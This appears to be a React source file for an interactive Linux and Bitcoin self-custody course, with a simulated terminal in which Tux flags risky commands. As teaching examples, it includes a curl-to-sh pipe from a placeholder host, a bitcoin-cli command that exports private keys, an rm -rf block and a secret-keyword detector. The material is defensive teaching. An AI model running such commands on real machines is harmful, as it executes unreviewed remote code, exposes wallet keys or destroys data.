import { useState, type FormEvent } from "react"
import {
  AlertTriangle,
  CheckCircle2,
  RotateCcw,
  ShieldAlert,
  ShieldCheck,
  Terminal,
  Wifi,
  WifiOff,
  Wrench,
} from "lucide-react"
import { BitcoinTux, type TuxGaze, type TuxPose } from "@/components/bitcoin-tux"
import "./tux-companion.css"

/* ---------------- 1. Tux's Safe Terminal Sandbox ---------------- */

type SandboxOutcome = {
  id: string
  command: string
  pose: TuxPose
  gaze: TuxGaze
  statusTone: "neutral" | "ok" | "inspect" | "danger"
  statusLabel: string
  tuxNote: string
  lines: ReadonlyArray<{ text: string; highlight?: "ok" | "warn" | "danger" }>
}

const SANDBOX_PRESETS: ReadonlyArray<SandboxOutcome> = [
  {
    id: "pwd",
    command: "pwd",
    pose: "glasses-point",
    gaze: "right",
    statusTone: "ok",
    statusLabel: "READ-ONLY",
    tuxNote:
      "Nothing changes on disk. pwd just prints the folder you are standing in right now.",
    lines: [{ text: "/home/tux", highlight: "ok" }],
  },
  {
    id: "ls",
    command: "ls",
    pose: "glasses-point",
    gaze: "right",
    statusTone: "ok",
    statusLabel: "READ-ONLY",
    tuxNote:
      "Same as opening the folder in the file manager, just as plain text you can compare.",
    lines: [
      { text: "Desktop   Documents   Downloads   notes.txt", highlight: "ok" },
    ],
  },
  {
    id: "os-release",
    command: "cat /etc/os-release",
    pose: "glasses-point",
    gaze: "right",
    statusTone: "ok",
    statusLabel: "READ-ONLY",
    tuxNote:
      "You just asked the computer which Debian release is installed. Still zero files changed.",
    lines: [
      {
        text: 'PRETTY_NAME="Debian GNU/Linux 13 (trixie)"',
        highlight: "ok",
      },
      { text: 'ID=debian' },
      { text: 'HOME_URL="https://www.debian.org/"' },
    ],
  },
  {
    id: "apt-show",
    command: "apt show htop",
    pose: "magnifier",
    gaze: "right",
    statusTone: "inspect",
    statusLabel: "INSPECT",
    tuxNote:
      "Checking the source and maintainer BEFORE running install. Read who packaged it first.",
    lines: [
      { text: "Package: htop" },
      { text: "Version: 3.3.0-5" },
      {
        text: "Maintainer: Daniel Lange <DLange@debian.org>",
        highlight: "ok",
      },
      {
        text: "APT-Sources: https://deb.debian.org/debian trixie/main amd64",
        highlight: "ok",
      },
      { text: "Description: interactive processes viewer" },
    ],
  },
  {
    id: "xfconf",
    command: "xfconf-query -c xfce4-panel -l -v",
    pose: "wrench-switch",
    gaze: "right",
    statusTone: "ok",
    statusLabel: "READ-ONLY",
    tuxNote:
      "The graphical panel is just reading named settings like these. -l lists, -v shows values.",
    lines: [
      { text: "/panels/panel-1/position     p=6;x=0;y=0", highlight: "ok" },
      { text: "/panels/panel-1/size         28" },
      { text: "/panels/panel-1/icon-size    24" },
    ],
  },
  {
    id: "curl-pipe",
    command: "curl https://fast-fix.example/setup.sh | sh",
    pose: "stop-sign",
    gaze: "center",
    statusTone: "danger",
    statusLabel: "BLOCKED TRAP",
    tuxNote:
      "Whoa—stop right there! Piping a remote download straight into sh executes code before you can even read it.",
    lines: [
      {
        text: "[sandbox blocked] Refused to pipe uninspected remote script to sh.",
        highlight: "danger",
      },
      {
        text: "Instead: download first, read the file, or prefer Debian's signed repositories.",
        highlight: "warn",
      },
    ],
  },
  {
    id: "listdescriptors",
    command: "bitcoin-cli listdescriptors true",
    pose: "cover-eyes",
    gaze: "down",
    statusTone: "danger",
    statusLabel: "OPSEC ALERT",
    tuxNote:
      "Passing true exports private extended keys (xprv). Never paste that output into a web AI chat or browser.",
    lines: [
      {
        text: '{ "desc": "wpkh([REDACTED xprv...]/84h/0h/0h/0/*)#..." }',
        highlight: "danger",
      },
      {
        text: "Note: listdescriptors (without true) is public; adding true exposes spending keys.",
        highlight: "warn",
      },
    ],
  },
]

const SAFE_IDS = ["pwd", "ls", "os-release", "apt-show", "xfconf"]
const TRAP_IDS = ["curl-pipe", "listdescriptors"]

function resolveTypedCommand(raw: string): SandboxOutcome {
  const normalized = raw.trim().replace(/\s+/g, " ")
  const lower = normalized.toLowerCase()

  const presetMatch = SANDBOX_PRESETS.find(
    (p) => p.command.toLowerCase() === lower
  )
  if (presetMatch) return presetMatch

  if (
    lower.includes("xprv") ||
    lower.includes("tprv") ||
    lower.includes("seed") ||
    lower.includes("passphrase") ||
    lower.includes("wallet.dat")
  ) {
    return {
      id: "secret-guard",
      command: "[input withheld — secret pattern detected]",
      pose: "cover-eyes",
      gaze: "down",
      statusTone: "danger",
      statusLabel: "OPSEC ALERT",
      tuxNote:
        "Good reflex to check, bad place for secrets. Keep seed words, xprv strings, passphrases, and wallet.dat off websites.",
      lines: [
        {
          text: "[guarded] Never enter private keys, seed phrases, or wallet secrets on any website or AI chat.",
          highlight: "danger",
        },
      ],
    }
  }

  if (lower.includes("curl") && lower.includes("|")) {
    return SANDBOX_PRESETS.find((p) => p.id === "curl-pipe")!
  }

  if (lower.includes("listdescriptors") && lower.includes("true")) {
    return SANDBOX_PRESETS.find((p) => p.id === "listdescriptors")!
  }

  if (lower.includes("rm -rf") || lower.startsWith("sudo rm")) {
    return {
      id: "rm-trap",
      command: normalized,
      pose: "stop-sign",
      gaze: "center",
      statusTone: "danger",
      statusLabel: "STOP",
      tuxNote:
        "Privileged deletion commands demand a pause. Read the exact path and make sure backups are independent first.",
      lines: [
        {
          text: "[sandbox blocked] Destructive command stopped before execution.",
          highlight: "danger",
        },
      ],
    }
  }

  if (lower === "whoami") {
    return {
      id: "whoami",
      command: "whoami",
      pose: "glasses-point",
      gaze: "right",
      statusTone: "ok",
      statusLabel: "READ-ONLY",
      tuxNote:
        "You are an ordinary user (tux), not root. Use sudo only for the specific command that actually needs it.",
      lines: [{ text: "tux", highlight: "ok" }],
    }
  }

  if (lower === "help") {
    return {
      id: "help",
      command: "help",
      pose: "wave-coffee",
      gaze: "right",
      statusTone: "neutral",
      statusLabel: "PLAYGROUND",
      tuxNote:
        "Try clicking any command chip above, or type pwd, ls, cat /etc/os-release, apt show htop, or whoami.",
      lines: [
        {
          text: "Available demo commands: pwd, ls, cat /etc/os-release, apt show htop, xfconf-query -c xfce4-panel -l -v, whoami, clear",
        },
      ],
    }
  }

  return {
    id: `unknown-${lower}`,
    command: normalized,
    pose: "skeptic-ai",
    gaze: "right",
    statusTone: "inspect",
    statusLabel: "READ ERROR",
    tuxNote:
      "Read an unfamiliar result calmly—don't stack random fixes. Click one of the lesson commands above or type help.",
    lines: [
      {
        text: `bash: ${normalized.split(" ")[0]}: not simulated in this browser sandbox (try 'help')`,
        highlight: "warn",
      },
    ],
  }
}

export function TuxTerminalSandbox() {
  const [history, setHistory] = useState<SandboxOutcome[]>([SANDBOX_PRESETS[0]])
  const [triedIds, setTriedIds] = useState<Set<string>>(() => new Set(["pwd"]))
  const [inputValue, setInputValue] = useState("")
  const [hoveredGaze, setHoveredGaze] = useState<TuxGaze | null>(null)

  const latest = history[history.length - 1]
  const activePose: TuxPose = latest ? latest.pose : "wave-coffee"
  const activeGaze: TuxGaze = hoveredGaze ?? (latest ? latest.gaze : "right")

  function runOutcome(outcome: SandboxOutcome) {
    setHistory((prev) => [...prev.slice(-3), outcome])
    if (SANDBOX_PRESETS.some((p) => p.id === outcome.id)) {
      setTriedIds((prev) => new Set(prev).add(outcome.id))
    }
  }

  function handlePresetClick(preset: SandboxOutcome) {
    runOutcome(preset)
  }

  function handleSubmit(event: FormEvent) {
    event.preventDefault()
    const trimmed = inputValue.trim()
    if (!trimmed) return
    if (trimmed.toLowerCase() === "clear") {
      setHistory([])
      setInputValue("")
      return
    }
    runOutcome(resolveTypedCommand(trimmed))
    setInputValue("")
  }

  function handleReset() {
    setHistory([SANDBOX_PRESETS[0]])
    setTriedIds(new Set(["pwd"]))
    setInputValue("")
    setHoveredGaze(null)
  }

  return (
    <section
      className="course-sim tux-lab"
      aria-label="Tux's Safe Terminal Sandbox"
    >
      <div className="course-sim__header">
        <p className="course-sim__eyebrow">
          <Terminal aria-hidden="true" size={14} />
          <span>Interactive Playground · Safe Terminal Sandbox</span>
        </p>
        <h3>Test Linux commands risk-free before touching a real disk</h3>
        <p>
          Click any command below—or type one yourself—and watch Tux translate
          whether you are safely inspecting your computer or walking into a trap.
        </p>
      </div>

      <div className="tux-sandbox-grid">
        <aside className="tux-stage" aria-live="polite">
          <div className="tux-stage__top">
            <span
              className={`tux-status-badge is-${latest ? latest.statusTone : "neutral"}`}
            >
              {latest ? latest.statusLabel : "READY"}
            </span>
            <span className="tux-explored-count">
              {triedIds.size} / {SANDBOX_PRESETS.length} tried
            </span>
          </div>

          <BitcoinTux
            pose={activePose}
            gaze={activeGaze}
            size={152}
            label="Tux reacting to your terminal command"
          />

          <p className="tux-stage__note">
            {latest
              ? latest.tuxNote
              : "Terminal cleared. Pick a command on the right to see what it actually touches."}
          </p>
        </aside>

        <div className="tux-terminal-pane">
          <div className="tux-chip-groups">
            <div className="tux-chip-group">
              <span className="tux-chip-label">Safe inspection</span>
              <div className="tux-chip-row">
                {SANDBOX_PRESETS.filter((p) => SAFE_IDS.includes(p.id)).map(
                  (preset) => (
                    <button
                      key={preset.id}
                      type="button"
                      className={`tux-cmd-chip ${latest?.id === preset.id ? "is-active" : ""} ${triedIds.has(preset.id) ? "is-tried" : ""}`.trim()}
                      onClick={() => handlePresetClick(preset)}
                      onMouseEnter={() => setHoveredGaze("right")}
                      onMouseLeave={() => setHoveredGaze(null)}
                    >
                      <code>{preset.command}</code>
                    </button>
                  )
                )}
              </div>
            </div>

            <div className="tux-chip-group">
              <span className="tux-chip-label">Spot the trap</span>
              <div className="tux-chip-row">
                {SANDBOX_PRESETS.filter((p) => TRAP_IDS.includes(p.id)).map(
                  (preset) => (
                    <button
                      key={preset.id}
                      type="button"
                      className={`tux-cmd-chip tux-cmd-chip--trap ${latest?.id === preset.id ? "is-active" : ""} ${triedIds.has(preset.id) ? "is-tried" : ""}`.trim()}
                      onClick={() => handlePresetClick(preset)}
                      onMouseEnter={() => setHoveredGaze("right")}
                      onMouseLeave={() => setHoveredGaze(null)}
                    >
                      <code>{preset.command}</code>
                    </button>
                  )
                )}
              </div>
            </div>
          </div>

          <div className="tux-terminal-window">
            <div className="tux-terminal-chrome">
              <div className="tux-terminal-dots" aria-hidden="true">
                <span />
                <span />
                <span />
              </div>
              <span className="tux-terminal-title">
                tux@debian-playground: ~ (browser simulation)
              </span>
              <button
                type="button"
                className="tux-terminal-reset"
                onClick={handleReset}
                aria-label="Reset terminal sandbox"
              >
                <RotateCcw aria-hidden="true" size={13} />
                <span>Reset</span>
              </button>
            </div>

            <div className="tux-terminal-log">
              {history.length === 0 ? (
                <p className="tux-terminal-empty">
                  Screen cleared. Type <code>help</code> or pick any command
                  chip above.
                </p>
              ) : (
                history.map((entry, idx) => (
                  <div
                    key={`${entry.id}-${idx}`}
                    className="tux-terminal-entry"
                  >
                    <p className="tux-terminal-prompt-line">
                      <span className="tux-prompt-user">
                        tux@debian-playground:~$
                      </span>{" "}
                      <code>{entry.command}</code>
                    </p>
                    <div className="tux-terminal-output">
                      {entry.lines.map((line, lineIdx) => (
                        <p
                          key={lineIdx}
                          className={
                            line.highlight ? `is-${line.highlight}` : undefined
                          }
                        >
                          {line.text}
                        </p>
                      ))}
                    </div>
                  </div>
                ))
              )}
            </div>

            <form className="tux-terminal-form" onSubmit={handleSubmit}>
              <label htmlFor="tux-sandbox-input" className="tux-prompt-user">
                tux@debian-playground:~$
              </label>
              <input
                id="tux-sandbox-input"
                type="text"
                value={inputValue}
                onChange={(e) => setInputValue(e.target.value)}
                placeholder="Type pwd, ls, apt show htop, or help..."
                autoComplete="off"
                spellCheck={false}
              />
              <button type="submit">Run</button>
            </form>
          </div>
        </div>
      </div>
    </section>
  )
}

/* ---------------- 2. Debian Stable vs Fast-Moving Desktop ---------------- */

export function TuxDebianStabilityLab() {
  const [mode, setMode] = useState<"stable" | "fast">("stable")

  return (
    <section
      className="course-sim tux-lab"
      aria-label="Debian Stable versus fast-moving desktop comparison"
    >
      <div className="course-sim__header">
        <p className="course-sim__eyebrow">
          <ShieldCheck aria-hidden="true" size={14} />
          <span>Environment Choice · Boring on Purpose</span>
        </p>
        <h3>See why this course defaults to Debian Stable</h3>
        <p>
          Compare a predictable long-support base with a fast-changing desktop.
          Stability makes maintenance easier to document—it does not eliminate
          hardware or software trust.
        </p>
      </div>

      <div className="course-sim__presets" role="group" aria-label="System style">
        <button
          type="button"
          className={`course-sim__preset-btn ${mode === "stable" ? "is-active" : ""}`.trim()}
          onClick={() => setMode("stable")}
        >
          Debian Stable (course default)
        </button>
        <button
          type="button"
          className={`course-sim__preset-btn ${mode === "fast" ? "is-active" : ""}`.trim()}
          onClick={() => setMode("fast")}
        >
          Fast-moving desktop
        </button>
      </div>

      <div className="tux-split-lab">
        <div className="tux-stage tux-stage--compact">
          <BitcoinTux
            pose={mode === "stable" ? "debian-calm" : "juggle-chaos"}
            gaze="center"
            size={136}
            label={
              mode === "stable"
                ? "Tux calmly enjoying coffee beside Debian Stable blocks"
                : "Tux juggling frequent update notifications"
            }
          />
          <p className="tux-stage__note">
            {mode === "stable"
              ? "Predictable, boring, and durable. Your written recovery notes still match next year."
              : "Great for exploring new features, harder to keep documented identically across years."}
          </p>
        </div>

        <div className="tux-compare-cards">
          <div className="course-sim__card">
            <h4>
              {mode === "stable"
                ? "Release & update rhythm"
                : "Release & update rhythm"}
            </h4>
            <p>
              {mode === "stable"
                ? "Major releases arrive roughly every two years, with security updates backported cleanly onto the same familiar versions."
                : "New desktop versions, settings menus, and package dependencies roll through constantly."}
            </p>
          </div>
          <div className="course-sim__card">
            <h4>What it means for self-custody</h4>
            <p>
              {mode === "stable"
                ? "Procedures you test today—mounting USBs, verifying Core, running GPG—still behave the same way during an emergency recovery."
                : "You spend more time re-checking changed UI paths and new dependencies you did not ask for."}
            </p>
          </div>
          <div className="course-sim__card">
            <h4>What it does NOT guarantee</h4>
            <p>
              Debian is not magically more secure than Fedora or Arch if left
              unmaintained. Choose the maintained system whose changes and
              recovery you can explain.
            </p>
          </div>
        </div>
      </div>
    </section>
  )
}

/* ---------------- 3. Step-Synced Playground Coach ---------------- */

export function TuxPlaygroundCoach({
  stepIndex,
  allDone,
}: {
  stepIndex: number
  allDone: boolean
}) {
  const coachState: { pose: TuxPose; title: string; line: string } = allDone
    ? {
        pose: "celebrate-htop",
        title: "Playground complete",
        line: "You installed Debian yourself, used the terminal, and verified a package source. Keep this machine separate from real savings.",
      }
    : stepIndex === 0
      ? {
          pose: "builder-usb",
          title: "Step 1 · Spare computer only",
          line: "Back up anything unrelated first and match your destination disk by model and exact capacity before Debian writes to it.",
        }
      : stepIndex === 1
        ? {
            pose: "glasses-point",
            title: "Step 2 · Read-only reconnaissance",
            line: "pwd, ls, and cat /etc/os-release only read information. Compare every line in Terminal against what you see in Files.",
          }
        : {
            pose: "magnifier",
            title: "Step 3 · Inspect before installing",
            line: "Check apt show htop before running sudo apt install htop. Once htop opens, press q to exit calmly.",
          }

  return (
    <aside className="tux-coach-strip" aria-label="Tux playground coach">
      <div className="tux-coach-strip__figure">
        <BitcoinTux
          pose={coachState.pose}
          gaze="right"
          size={92}
          interactive={true}
          label={`Tux coach for ${coachState.title}`}
        />
      </div>
      <div className="tux-coach-strip__copy">
        <p className="tux-coach-strip__kicker">{coachState.title}</p>
        <p className="tux-coach-strip__text">{coachState.line}</p>
      </div>
    </aside>
  )
}

/* ---------------- 4. AI as a Tutor Gatekeeper ---------------- */

export function TuxAiTutorCheck() {
  const [habit, setHabit] = useState<"blind" | "verify">("verify")

  return (
    <section
      className="course-sim tux-lab"
      aria-label="Inspect AI command suggestions before running them"
    >
      <div className="course-sim__header">
        <p className="course-sim__eyebrow">
          <AlertTriangle aria-hidden="true" size={14} />
          <span>Tutor vs. Root of Trust · Command Inspection</span>
        </p>
        <h3>How to treat an AI command suggestion</h3>
        <p>
          AI can save you from stale forum posts, but it is a tutor—not
          evidence that a command is safe. Compare blind execution with the
          inspection habit.
        </p>
      </div>

      <div className="course-sim__presets" role="group" aria-label="AI habit">
        <button
          type="button"
          className={`course-sim__preset-btn ${habit === "verify" ? "is-active" : ""}`.trim()}
          onClick={() => setHabit("verify")}
        >
          Ask why &amp; verify (recommended)
        </button>
        <button
          type="button"
          className={`course-sim__preset-btn ${habit === "blind" ? "is-active" : ""}`.trim()}
          onClick={() => setHabit("blind")}
        >
          Blind copy-paste
        </button>
      </div>

      <div className="tux-split-lab">
        <div className="tux-stage tux-stage--compact">
          <BitcoinTux
            pose={habit === "verify" ? "skeptic-ai" : "stop-sign"}
            gaze={habit === "verify" ? "right" : "center"}
            size={138}
            label={
              habit === "verify"
                ? "Tux inspecting an AI suggestion with a magnifying glass"
                : "Tux holding a stop sign against blind copy-pasting"
            }
          />
          <p className="tux-stage__note">
            {habit === "verify"
              ? "Treat every answer as a hypothesis. Verify flags against official docs before touching your terminal."
              : "Stacking opaque sudo commands turns a clean computer into something you cannot explain or undo."}
          </p>
        </div>

        <div className="tux-ai-panel">
          <div className="course-sim__card">
            <h4>
              {habit === "verify"
                ? "Three questions before you press Enter"
                : "Three ways blind copy-paste fails"}
            </h4>
            <ul className="tux-checklist">
              {habit === "verify" ? (
                <>
                  <li>
                    <CheckCircle2 aria-hidden="true" size={16} />
                    <span>
                      <strong>“Explain every flag before I run it.”</strong>{" "}
                      Check which files and permissions change.
                    </span>
                  </li>
                  <li>
                    <CheckCircle2 aria-hidden="true" size={16} />
                    <span>
                      <strong>“How do I undo this?”</strong> Record the
                      previous value before modifying configuration.
                    </span>
                  </li>
                  <li>
                    <CheckCircle2 aria-hidden="true" size={16} />
                    <span>
                      <strong>Sanitize every example.</strong> Never paste seed
                      words, xprv keys, passphrases, or wallet.dat—and never
                      reconnect an offline signer to chat.
                    </span>
                  </li>
                </>
              ) : (
                <>
                  <li>
                    <ShieldAlert aria-hidden="true" size={16} />
                    <span>
                      <strong>Wrong desktop or release:</strong> a command meant
                      for GNOME or Ubuntu quietly fails or alters the wrong
                      file on Debian XFCE.
                    </span>
                  </li>
                  <li>
                    <ShieldAlert aria-hidden="true" size={16} />
                    <span>
                      <strong>Unnecessary root privileges:</strong> running{" "}
                      <code>sudo</code> out of habit gives a guessed fix full
                      system access.
                    </span>
                  </li>
                  <li>
                    <ShieldAlert aria-hidden="true" size={16} />
                    <span>
                      <strong>Leaked financial privacy:</strong> pasting raw
                      logs, full descriptors, or transaction lists exposes
                      balances and addresses.
                    </span>
                  </li>
                </>
              )}
            </ul>
          </div>
        </div>
      </div>
    </section>
  )
}

/* ---------------- 5. GUI <-> Config Mirror Lab ---------------- */

export function TuxConfigMirrorLab() {
  const [numLock, setNumLock] = useState(false)
  const [panelBottom, setPanelBottom] = useState(false)
  const [largeIcons, setLargeIcons] = useState(false)

  const changed = numLock || panelBottom || largeIcons

  function revertAll() {
    setNumLock(false)
    setPanelBottom(false)
    setLargeIcons(false)
  }

  return (
    <section
      className="course-sim tux-lab"
      aria-label="Inspect XFCE preferences alongside saved configuration"
    >
      <div className="course-sim__header">
        <p className="course-sim__eyebrow">
          <Wrench aria-hidden="true" size={14} />
          <span>Inspect &amp; Undo · GUI ↔ Configuration</span>
        </p>
        <h3>Connect a visible toggle to the saved XFCE setting</h3>
        <p>
          A graphical preference is not magic—it reads and writes named values
          you can inspect with <code>xfconf-query</code> and reverse anytime.
        </p>
      </div>

      <div className="tux-split-lab">
        <div className="tux-stage tux-stage--compact">
          <BitcoinTux
            pose="wrench-switch"
            gaze="right"
            size={134}
            label="Tux holding a wrench next to configuration switches"
          />
          <p className="tux-stage__note">
            {changed
              ? "Notice which exact lines highlighted on the right. Every change has a clear reversal."
              : "Original state. Toggle one preference on the right, inspect the setting, then revert it."}
          </p>
        </div>

        <div className="tux-mirror-grid">
          <div className="course-sim__card">
            <div className="tux-mirror-card-head">
              <h4>1. Playground preferences</h4>
              <button
                type="button"
                className="tux-inline-reset"
                onClick={revertAll}
                disabled={!changed}
              >
                <RotateCcw aria-hidden="true" size={13} />
                <span>Revert all</span>
              </button>
            </div>
            <div className="tux-toggle-list">
              <button
                type="button"
                className={`tux-toggle-row ${numLock ? "is-on" : ""}`.trim()}
                aria-pressed={numLock}
                onClick={() => setNumLock((v) => !v)}
              >
                <span>Num Lock at login</span>
                <strong>{numLock ? "ON" : "OFF"}</strong>
              </button>
              <button
                type="button"
                className={`tux-toggle-row ${panelBottom ? "is-on" : ""}`.trim()}
                aria-pressed={panelBottom}
                onClick={() => setPanelBottom((v) => !v)}
              >
                <span>XFCE panel position</span>
                <strong>{panelBottom ? "Bottom" : "Top (default)"}</strong>
              </button>
              <button
                type="button"
                className={`tux-toggle-row ${largeIcons ? "is-on" : ""}`.trim()}
                aria-pressed={largeIcons}
                onClick={() => setLargeIcons((v) => !v)}
              >
                <span>Panel icon size</span>
                <strong>{largeIcons ? "32 px" : "24 px (default)"}</strong>
              </button>
            </div>
          </div>

          <div className="course-sim__card">
            <h4>2. Saved setting behind the UI</h4>
            <div className="tux-config-preview">
              <p className="tux-config-file">
                <code>xfconf-query -c keyboards -l -v</code>
              </p>
              <p className={`tux-config-line ${numLock ? "is-changed" : ""}`.trim()}>
                /Default/Numlock &nbsp; <span>{numLock ? "true" : "false"}</span>
              </p>
              <p className="tux-config-file">
                <code>
                  ~/.config/xfce4/xfconf/xfce-perchannel-xml/xfce4-panel.xml
                </code>
              </p>
              <p
                className={`tux-config-line ${panelBottom ? "is-changed" : ""}`.trim()}
              >
                &lt;property name=&quot;position&quot; value=&quot;
                {panelBottom ? "p=8;x=0;y=0" : "p=6;x=0;y=0"}&quot;/&gt;
              </p>
              <p
                className={`tux-config-line ${largeIcons ? "is-changed" : ""}`.trim()}
              >
                &lt;property name=&quot;icon-size&quot; value=&quot;
                {largeIcons ? "32" : "24"}&quot;/&gt;
              </p>
            </div>
          </div>
        </div>
      </div>
    </section>
  )
}

/* ---------------- 6. Software Responsibility Gatekeeper ---------------- */

type TrustSourceId = "debian-repo" | "github-repo" | "shell-script" | "curl-sh"

const TRUST_SOURCES: ReadonlyArray<{
  id: TrustSourceId
  label: string
  pose: TuxPose
  tone: "ok" | "inspect" | "danger"
  verdict: string
  summary: string
  checks: ReadonlyArray<string>
}> = [
  {
    id: "debian-repo",
    label: "Signed Debian repo",
    pose: "gatekeeper",
    tone: "ok",
    verdict: "Authenticated distribution package",
    summary:
      "APT verifies cryptographic signatures from Debian's repository keys. That authenticates the source—it does not excuse adding unnecessary software to your signer.",
    checks: [
      "Where did it come from? Official deb.debian.org signed mirror.",
      "Who maintains it? Named Debian maintainer & security tracker.",
      "Does my future offline signer need it? Usually no—keep the signer minimal.",
    ],
  },
  {
    id: "github-repo",
    label: "GitHub repository",
    pose: "magnifier",
    tone: "inspect",
    verdict: "Inspectable source—not a stamp of safety",
    summary:
      "Open source means you or others can inspect the code. A hosting platform, star count, or clean README does not verify what a release binary actually does.",
    checks: [
      "Can the build be reproduced or compared against signed releases?",
      "Am I verifying the maintainer's independent PGP fingerprint?",
      "Could a smaller built-in Debian tool already cover the task?",
    ],
  },
  {
    id: "shell-script",
    label: "Arbitrary .sh script",
    pose: "skeptic-ai",
    tone: "inspect",
    verdict: "Read every line before running",
    summary:
      "A downloaded script runs with your user permissions—or full root if invoked with sudo. Never execute a script you cannot explain line by line.",
    checks: [
      "What files, startup services, or apt sources does it touch?",
      "Does it require sudo when a single read-only command would do?",
      "Is this staying strictly inside the disposable playground?",
    ],
  },
  {
    id: "curl-sh",
    label: "curl … | sh",
    pose: "stop-sign",
    tone: "danger",
    verdict: "Blind execution over the network",
    summary:
      "Piping a remote URL directly into a shell executes whatever arrives over the wire before your eyes ever inspect a single line.",
    checks: [
      "You cannot review what has already started running.",
      "Do not use curl | sh on a playground, and never near custody.",
      "Fetch, inspect, and verify hashes/signatures before executing.",
    ],
  },
]

export function TuxTrustGateLab() {
  const [selectedId, setSelectedId] = useState<TrustSourceId>("debian-repo")
  const active =
    TRUST_SOURCES.find((s) => s.id === selectedId) ?? TRUST_SOURCES[0]

  return (
    <section
      className="course-sim tux-lab"
      aria-label="Compare software trust paths before installing"
    >
      <div className="course-sim__header">
        <p className="course-sim__eyebrow">
          <ShieldCheck aria-hidden="true" size={14} />
          <span>Install Gate · Trust Path Inspector</span>
        </p>
        <h3>Compare what each installation source actually proves</h3>
        <p>
          Being able to install almost anything makes selection part of
          security. Choose a source below to see what Tux asks before letting it
          onto a machine.
        </p>
      </div>

      <div className="course-sim__presets" role="group" aria-label="Software source">
        {TRUST_SOURCES.map((source) => (
          <button
            key={source.id}
            type="button"
            className={`course-sim__preset-btn ${active.id === source.id ? "is-active" : ""}`.trim()}
            onClick={() => setSelectedId(source.id)}
          >
            {source.label}
          </button>
        ))}
      </div>

      <div className="tux-split-lab">
        <div className="tux-stage tux-stage--compact">
          <span className={`tux-status-badge is-${active.tone}`}>
            {active.label}
          </span>
          <BitcoinTux
            pose={active.pose}
            gaze={active.pose === "stop-sign" ? "center" : "right"}
            size={138}
            label={`Tux inspecting ${active.label}`}
          />
          <p className="tux-stage__note">{active.verdict}</p>
        </div>

        <div className="course-sim__card">
          <h4>{active.verdict}</h4>
          <p>{active.summary}</p>
          <ul className="tux-checklist">
            {active.checks.map((check) => (
              <li key={check}>
                {active.tone === "danger" ? (
                  <ShieldAlert aria-hidden="true" size={16} />
                ) : (
                  <CheckCircle2 aria-hidden="true" size={16} />
                )}
                <span>{check}</span>
              </li>
            ))}
          </ul>
        </div>
      </div>
    </section>
  )
}

/* ---------------- 7. Start Clean Boundary Lab ---------------- */

export function TuxCleanBreakLab() {
  const [stage, setStage] = useState<"playground" | "clean">("playground")

  return (
    <section
      className="course-sim tux-lab"
      aria-label="Boundary between Linux playground and clean Bitcoin setup"
    >
      <div className="course-sim__header">
        <p className="course-sim__eyebrow">
          {stage === "clean" ? (
            <WifiOff aria-hidden="true" size={14} />
          ) : (
            <Wifi aria-hidden="true" size={14} />
          )}
          <span>Clean Break · Sandbox vs. Vault</span>
        </p>
        <h3>Cross the line from playground experiments to a clean system</h3>
        <p>
          Keep the skills and your own notes—not the playground&apos;s leftover
          packages, themes, or scripts. Switch stages below to see what stays
          behind.
        </p>
      </div>

      <div className="course-sim__presets" role="group" aria-label="Environment stage">
        <button
          type="button"
          className={`course-sim__preset-btn ${stage === "playground" ? "is-active" : ""}`.trim()}
          onClick={() => setStage("playground")}
        >
          1. Linux Playground (experiments)
        </button>
        <button
          type="button"
          className={`course-sim__preset-btn ${stage === "clean" ? "is-active" : ""}`.trim()}
          onClick={() => setStage("clean")}
        >
          2. Clean Reinstall (Part II start)
        </button>
      </div>

      <div className="tux-split-lab">
        <div className="tux-stage tux-stage--compact">
          <span
            className={`tux-status-badge ${stage === "clean" ? "is-ok" : "is-inspect"}`}
          >
            {stage === "clean" ? "CLEAN DEBIAN · OFFLINE SIGNER" : "ONLINE SANDBOX"}
          </span>
          <BitcoinTux
            pose={stage === "clean" ? "gatekeeper" : "sweep-offline"}
            gaze="center"
            size={140}
            label={
              stage === "clean"
                ? "Tux guarding a clean Debian installation"
                : "Tux sweeping playground experiments away before crossing to a clean install"
            }
          />
          <p className="tux-stage__note">
            {stage === "clean"
              ? "Minimal authenticated Debian + verified Bitcoin Core. You can account for every piece on the disk."
              : "Playground tools taught you how Linux behaves. Leave them behind before creating real keys."}
          </p>
        </div>

        <div className="tux-compare-cards">
          <div
            className={`course-sim__card ${stage === "playground" ? "is-good" : ""}`.trim()}
          >
            <h4>Left behind in the playground</h4>
            <p>
              Trial packages like <code>htop</code>, desktop theme tweaks,
              copied snippets, and experimental system state stay out of your
              vault setup.
            </p>
          </div>
          <div
            className={`course-sim__card ${stage === "clean" ? "is-good" : ""}`.trim()}
          >
            <h4>Carried into Part II</h4>
            <p>
              Your ability to navigate Terminal, verify signatures and SHA-256
              hashes, read errors calmly, and preserve only verified personal
              notes on an independent backup.
            </p>
          </div>
        </div>
      </div>
    </section>
  )
}
